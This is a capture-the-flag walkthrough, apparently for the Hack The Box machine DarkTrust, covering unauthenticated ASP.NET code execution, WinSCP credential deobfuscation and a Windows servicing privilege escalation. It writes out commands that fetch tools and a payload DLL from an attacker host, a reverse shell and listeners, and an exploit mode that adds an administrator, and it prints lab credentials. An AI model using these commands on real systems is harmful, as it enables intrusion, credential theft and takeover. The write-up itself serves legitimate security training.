# HTB: DarkTrust

> **Box:** DarkTrust  
> **OS:** Windows Server 2025  
> **Difficulty:** Medium  
> **Date:** 2026-12-16


## Overview
<img src="https://cdn.services-k8s.prod.aws.htb.systems/content/machines/avatar/a36d6622-2715-456a-a74a-6fafc63d619d-1796914984.png" style="width:200px; height:200px;" alt="HTB machine avatar">

- **Target:** `10.129.238.182` (hostname `DARKTRUST`, standalone Windows Server 2025)
- **OS:** Microsoft Windows Server 2025 Datacenter, Build `10.0.26100.33296` (24H2, KB5120233)
- **Exposed services:** `443/tcp` (HTTPS, IIS/ASP.NET), `3389/tcp` (RDP)

DarkTrust is a Windows Server 2025 machine exposing IIS over HTTPS and RDP. The foothold comes from **CVE-2026-142748 (NemesIIS)**, an unauthenticated remote code execution bug in classic ASP.NET on .NET Framework. By abusing cookieless-session URL rewriting, path normalization, and unsafe VB.NET code generation, we load a .NET assembly in memory and obtain a shell as `darktrust\svc_web`.

Post-exploitation enumeration reveals a `WinSCP.ini` file containing a reversibly obfuscated password for the local user `sarah`. After pivoting into an **interactive** session as `sarah`, we exploit **CVE-2026-88235 (TrustFall)**, a confused-deputy local privilege escalation in Windows Component-Based Servicing (CBS) / TrustedInstaller. The exploit coerces `TiWorker.exe` (running as `SYSTEM`) to execute our payload, giving `NT AUTHORITY\SYSTEM` and access to `root.txt`.

**Attack chain:**

1. Enumerate IIS/RDP and identify a Windows Server 2025 ASP.NET target.
2. Exploit **CVE-2026-142748 (NemesIIS)** for unauthenticated RCE as `darktrust\svc_web`.
3. Enumerate local files and recover saved WinSCP credentials for `sarah`.
4. Obtain an interactive shell as `sarah` (required for the CBS primitive).
5. Exploit **CVE-2026-88235 (TrustFall / CBS confused deputy)** to escalate to `NT AUTHORITY\SYSTEM`.

---

## Skills Learned

- ASP.NET cookieless-session exploitation (CVE-2026-142748 / NemesIIS)
- Understanding WinSxS/.NET Framework request-routing abuse in IIS
- WinSCP stored-credential deobfuscation
- Why interactive logon context matters for certain local exploits
- TrustedInstaller/CBS confused-deputy privilege escalation (CVE-2026-88235 / TrustFall)

---

## 1. Reconnaissance

We start with a full TCP scan and service/version detection:

```bash
nmap -sCV -O -T4 -p- -oN nmap.txt 10.129.238.182
```

Relevant results:

```text
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?    (IIS, TLS cert CN=DarkTrust)
| tls-alpn:
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=DarkTrust
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Key observations:

- The host identifies itself as `DARKTRUST` (standalone, not obviously domain-joined from the exposed surface).
- `443/tcp` serves an ASP.NET/IIS application over HTTPS (HTTP/2 ALPN is advertised).
- `3389/tcp` exposes RDP, which becomes useful later once valid credentials are recovered.
- The product version `10.0.26100` points to Windows Server 2025.

With only IIS and RDP exposed, the most promising unauthenticated attack surface is the ASP.NET application on port 443.

---

## 2. Initial Foothold - CVE-2026-142748 (NemesIIS)

### 2.1 Vulnerability Background

**CVE-2026-142748 (NemesIIS)** is an unauthenticated remote code execution vulnerability in classic ASP.NET on .NET Framework. It chains multiple ASP.NET/IIS parsing and compilation behaviors into in-memory code execution. At a high level, the exploit works in three stages:

1. **Path traversal via multi-dot normalization.** In ASP.NET applications targeting framework versions below 4.6.2 (a common default), legacy path normalization collapses multi-dot segments so `...` becomes `..`. HTTP.sys and IIS treat `...` as a normal directory name and pass the request through, but ASP.NET later resolves it as a parent traversal. Padding the URL past the 260-character path-length threshold also weakens a secondary path validation check.

2. **Stale pointer in the cookieless-session URL rewriter.** ASP.NET supports cookieless sessions embedded in the URL path using the form `/(S(sessionid))/page.aspx`. The URL rewriter records a query offset when it first encounters `?`, but when `..` segments collapse directories, the write pointer moves backward while the saved query offset does not. This desynchronization allows traversal characters that were originally treated as query text to end up in the rewritten request path. A minimal token such as `/(X(A))/` combined with a `..?` sequence is enough to push traversal segments past validation.

3. **VB.NET code injection during page compilation.** The traversal is used to reach a `default.aspx` page from the .NET Framework WinSxS component store (present on .NET Framework 4.x hosts). When ASP.NET compiles that page, it embeds request-controlled path data into a VB.NET `#ExternalSource` directive without proper escaping. By injecting Unicode line separators (`U+2028`) and curly double quotes (`U+201C` / `U+201D`) into the URL, we can break out of the directive and inject VB.NET code that calls `Assembly.Load(...)` to fetch and execute a .NET assembly in memory. The injected code runs as a static type initializer, so it executes before ASP.NET returns its path-validation error. The server may still respond with `500 Internal Server Error`, but the payload has already run inside the IIS worker process.

The result is code execution in the IIS application-pool context.

### 2.2 Exploitation

The target was confirmed vulnerable to NemesIIS. The working WinSxS component and page on this host were:

- **WinSxS component:** `x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3`
- **Page:** `default.aspx`

Using the public proof-of-concept, we pointed the exploit at the target and configured a callback (for stage delivery) and a listener (for the interactive shell):

```bash
python3 nemesiis.py --target https://10.129.238.182 --insecure \
  --callback 10.10.17.213:9100 --shell 10.10.17.213:4144
```

Execution output:

```text
[*] target resolves to: 10.129.238.182
[*] callback on 0.0.0.0:9100, shell listen on 0.0.0.0:4144
[*] serving stage2 (6656 bytes) sha256=7c01cf967793bc62
[*] trying x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8 / default.aspx
[*] response: HTTP/1.1 404 Not Found
[*] trying x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22 / default.aspx
[*] response: HTTP/1.1 404 Not Found
[*] trying x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515 / default.aspx
[*] response: HTTP/1.1 404 Not Found
[*] trying x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3 / default.aspx
[*] stage2 fetched by 10.129.238.182
[*] response: HTTP/1.1 500 Internal Server Error
[*] shell connected from 10.129.238.182:49163
```

The `500 Internal Server Error` is expected in this exploit flow: the malicious payload executes during compilation/initialization before ASP.NET finishes handling the request.

Shell confirmation:

```text
C:\>whoami
darktrust\svc_web
```

We now have code execution as the IIS service account `darktrust\svc_web`.

### 2.3 Exploitation Notes

A few target-specific details mattered during exploitation:

- A fixed padding value (`s*42`) was required for reliable path handling.
- A raw `+` character in the injected URL path broke routing; `%26` was used for the VB.NET `&` operator instead.
- `Process.Start` / `WScript.Shell.Exec` did not work in the injected context, but file read/write and in-memory .NET assembly loading did. This is why the staged in-memory payload was the reliable execution path.

---

## 3. Post-Exploitation Enumeration as `svc_web`

With a foothold on the host, we enumerated users, privileges, and interesting local files:

```dos
whoami /all
net users
net localgroup administrators
dir C:\Users /a /b
dir C:\ /a
dir C:\inetpub\wwwroot /s /b
```

Interesting findings:

- Local users present: `Administrator`, `david`, `James`, `sarah`, `svc_web`
- Only `Administrator` was a member of the local Administrators group.
- `svc_web` had no impersonation privileges (notably no `SeImpersonatePrivilege`), so Potato-style escalation was not viable from this context.
- `C:\Users\Public\setup.ps1` existed and looked like a provisioning script.
- `C:\Program Files\WinSCP\WinSCP.ini` existed, which is a high-value credential-loot target.

### 3.1 Provisioning Artifacts (Context)

`C:\Users\Public\setup.ps1` showed how the machine was configured (deploying `default.aspx`/`web.config`, creating a self-signed certificate, binding HTTPS on 443, and removing HTTP):

```powershell
# DarkTrust machine setup - run as Administrator
# 1. Deploy default.aspx and web.config
$wwwroot = "C:\inetpub\wwwroot"

# default.aspx - download from Kali HTTP server
Invoke-WebRequest -Uri "http://10.10.14.3:8888/default.aspx" -OutFile "$wwwroot\default.aspx"
Invoke-WebRequest -Uri "http://10.10.14.3:8888/web.config" -OutFile "$wwwroot\web.config"
...
New-WebBinding -Name "Default Web Site" -Protocol https -Port 443 -IPAddress "*"
...
Remove-WebBinding -Name "Default Web Site" -Protocol http -Port 80
```

`C:\inetpub\wwwroot\web.config` exposed ASP.NET `machineKey` settings:

```xml
<machineKey
  validationKey="C7B7A4D0E6F2489BB31D4E83A0C5F6E7D8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6E7F8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3"
  decryptionKey="A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6E7F8A9B0C1D2E3F4"
  validation="SHA1"
  decryption="3DES" />
```

These values are sensitive ASP.NET secrets (useful in ViewState/cookie-forgery scenarios), but they did not directly provide local OS credentials. The more immediate lateral-movement lead was the WinSCP configuration.

---

## 4. Credential Loot - WinSCP Saved Session

Reading the WinSCP configuration revealed a saved session for `sarah`:

```dos
type "C:\Program Files\WinSCP\WinSCP.ini"
```

Relevant entries:

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53

[Configuration\Security]
UseMasterPassword=0
```

This is important because WinSCP's saved passwords are only **obfuscated** when `UseMasterPassword=0`; they are not strongly encrypted with a user-controlled master secret. The obfuscation is reversible if the session metadata (notably username and hostname) is known.

Using the standard WinSCP simple-deobfuscation algorithm (`SIMPLE_MAGIC = 0xA3`, key derived from `username + hostname`), we recovered the plaintext password locally:

```bash
python3 winscp_decrypt.py dc.darktrust.htb sarah 'A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53'
```

```text
[+] password : eHZGymcLkQnN7!
```

Recovered credential:

```text
sarah : eHZGymcLkQnN7!
```

This was a local deobfuscation of stored data, not a brute-force attack.

---

## 5. Lateral Movement - `svc_web` -> `sarah` (Interactive)

We now had valid credentials for `sarah`, but the current shell was running as a service account in a non-interactive context. A direct `Start-Process -Credential` attempt from the service shell failed with `Access is denied`.

Two practical options were available:

- RDP to the host as `sarah` (port `3389` was open), or
- Use a helper such as **RunasCs** to spawn a process/reverse shell under `sarah`.

RunasCs was used to obtain a shell as `sarah`. First, host the binary and catch a listener:

```bash
wget https://github.com/antonioCoco/RunasCs/releases/latest/download/RunasCs.zip -O RunasCs.zip
unzip -o RunasCs.zip -d RunasCs
python3 -m http.server 7000 -d RunasCs

nc -lvnp 4445
```

Then transfer and execute it from the foothold:

```dos
certutil -urlcache -split -f http://10.10.17.213:7000/RunasCs.exe C:\Windows\Temp\rc.exe
C:\Windows\Temp\rc.exe sarah "eHZGymcLkQnN7!" cmd.exe -r 10.10.17.213:4445 -l 2
```

After pivoting, we confirmed the new context:

```text
darktrust\sarah
Groups: Remote Desktop Users, Users, Interactive, ...
Privileges: SeChangeNotifyPrivilege (Default Enabled), SeIncreaseWorkingSetPrivilege (Disabled)
```

`sarah` is a normal local user with no Administrators-group membership and no useful token privileges for a Potato-style escalation. Password reuse against the local Administrator account did not work.

The important gain here is not higher privilege yet, but an **interactive** user context. That matters for the next stage.

---

## 6. Privilege Escalation - CVE-2026-88235 (TrustFall)

### 6.1 Local Enumeration and Patch Context

As `sarah`, standard local privesc checks (services, scheduled tasks, AlwaysInstallElevated, writable paths, WinPEAS) did not reveal an obvious misconfiguration.

Host and patch information:

```powershell
systeminfo
```

```text
Host Name:                 DARKTRUST
OS Name:                   Microsoft Windows Server 2025 Datacenter
OS Version:                10.0.26100 N/A Build 26100
...
Hotfix(s):                 3 Hotfix(s) Installed.
                           [01]: KB5042098
                           [02]: KB5120233
                           [03]: KB5120232
```

The effective build/UBR context (`26100.33296`, August 2026 cumulative level) means older 2025 kernel LPEs that were already fixed in that cumulative chain (for example CVE-2025-62215 / CVE-2025-60716 class checks) were not promising.

### 6.2 Vulnerability Background

**CVE-2026-88235 (TrustFall)** is a local privilege escalation in Windows Component-Based Servicing (CBS) / TrustedInstaller. The CBS Session COM surface can be reached by a user with an **interactive** logon token. Through `ICbsSession` / `ICSIExternalTransformerExecutor`, a crafted manifest using the `CopyData` transformer can coerce `TrustedInstaller` / `TiWorker.exe` (running as `SYSTEM`) into creating/copying files in protected locations.

In practice, this gives a SYSTEM-level confused-deputy file-write primitive that can be turned into code execution as `NT AUTHORITY\SYSTEM` (for example, by placing a malicious DLL in a privileged load path). The key precondition is an interactive session - which is why pivoting from `svc_web` to `sarah` was necessary.

This host was a good candidate because:

- It was running Windows Server 2025 build `26100.33296` (before the September 2026 servicing-stack fix for this issue).
- `sarah` had an interactive token (`INTERACTIVE` group present).

### 6.3 Validating the Primitive

The public TrustFall PoC was transferred to the target:

```dos
certutil -urlcache -split -f http://10.10.17.213:8888/TrustFall.exe C:\Windows\Temp\TrustFall.exe
```

Validation commands:

```dos
C:\Windows\Temp\TrustFall.exe check
C:\Windows\Temp\TrustFall.exe selftest
```

Observed result:

```text
OS:            10.0.26100.33296
Product:       not in the CVE-2026-88235 affected list
Status:        unknown / not listed for this CVE
Interactive:   yes
...
[+] PASS: TiWorker created ...\copied.txt through the CBS CopyData transformer.
    The confused-deputy primitive is live on this host.
```

Even though the binary's hardcoded affected-product table did not explicitly list this Server 2025 SKU, the `selftest` confirmed the critical point: the CBS `CopyData` confused-deputy primitive was live on the host.

### 6.4 Exploitation to SYSTEM

To turn the primitive into SYSTEM execution, we used the PoC's `run` mode with a malicious DLL payload. The WER `phoneinfo.dll` chain was used from the interactive `sarah` session.

Transfer the payload DLL (and the PoC if not already present):

```dos
certutil -urlcache -split -f http://10.10.17.213:8888/TrustFall.exe C:\Windows\Temp\TrustFall.exe
certutil -urlcache -split -f http://10.10.17.213:8888/payload.dll  C:\Windows\Temp\payload.dll
```

Run the exploit:

```dos
C:\Windows\Temp\TrustFall.exe run --payload C:\Windows\Temp\payload.dll --shell
```

Equivalent/alternative modes supported by the PoC:

```dos
TrustFall.exe run --payload C:\Windows\Temp\payload.dll --add-admin --force
TrustFall.exe run --payload C:\Windows\Temp\payload.dll --exec "<cmd>"
```

After the payload executed in the `NT AUTHORITY\SYSTEM` context, we obtained Administrator/SYSTEM access and could read the root flag

## 7. Loot / Flags

| Item | Value |
|---|---|
| User context (foothold) | `darktrust\svc_web` |
| Recovered credential | `sarah : eHZGymcLkQnN7!` |
| Interactive pivot user | `darktrust\sarah` |
| Privileged context | `NT AUTHORITY\SYSTEM` / local Administrator |


---

## 8. Key Takeaways

- **NemesIIS (CVE-2026-142748)** is a strong example of a modern IIS/.NET exploit chain: request parsing quirks, URL-rewriter state confusion, and unsafe compilation behavior combine into unauthenticated RCE.
- The foothold context matters. `svc_web` had file-read/RCE impact but lacked token privileges for common local escalation techniques.
- A saved **WinSCP.ini** session with `UseMasterPassword=0` exposed reusable credentials because WinSCP's default password protection in that mode is reversible obfuscation.
- The move to an **interactive** `sarah` session was not just convenience; **TrustFall (CVE-2026-88235)** depends on an interactive token to reach the vulnerable CBS COM workflow.
- **TrustFall** provided a reliable SYSTEM primitive on this unpatched Server 2025 build by coercing TrustedInstaller/CBS into a confused-deputy file operation.

---

## References

- https://github.com/dinosn/CVE-2026-142748
- https://github.com/antonioCoco/RunasCs
- https://github.com/crisprss/CVE-2026-88235
- https://github.com/wa6n3r/CVE-2026-88235
- https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-88235
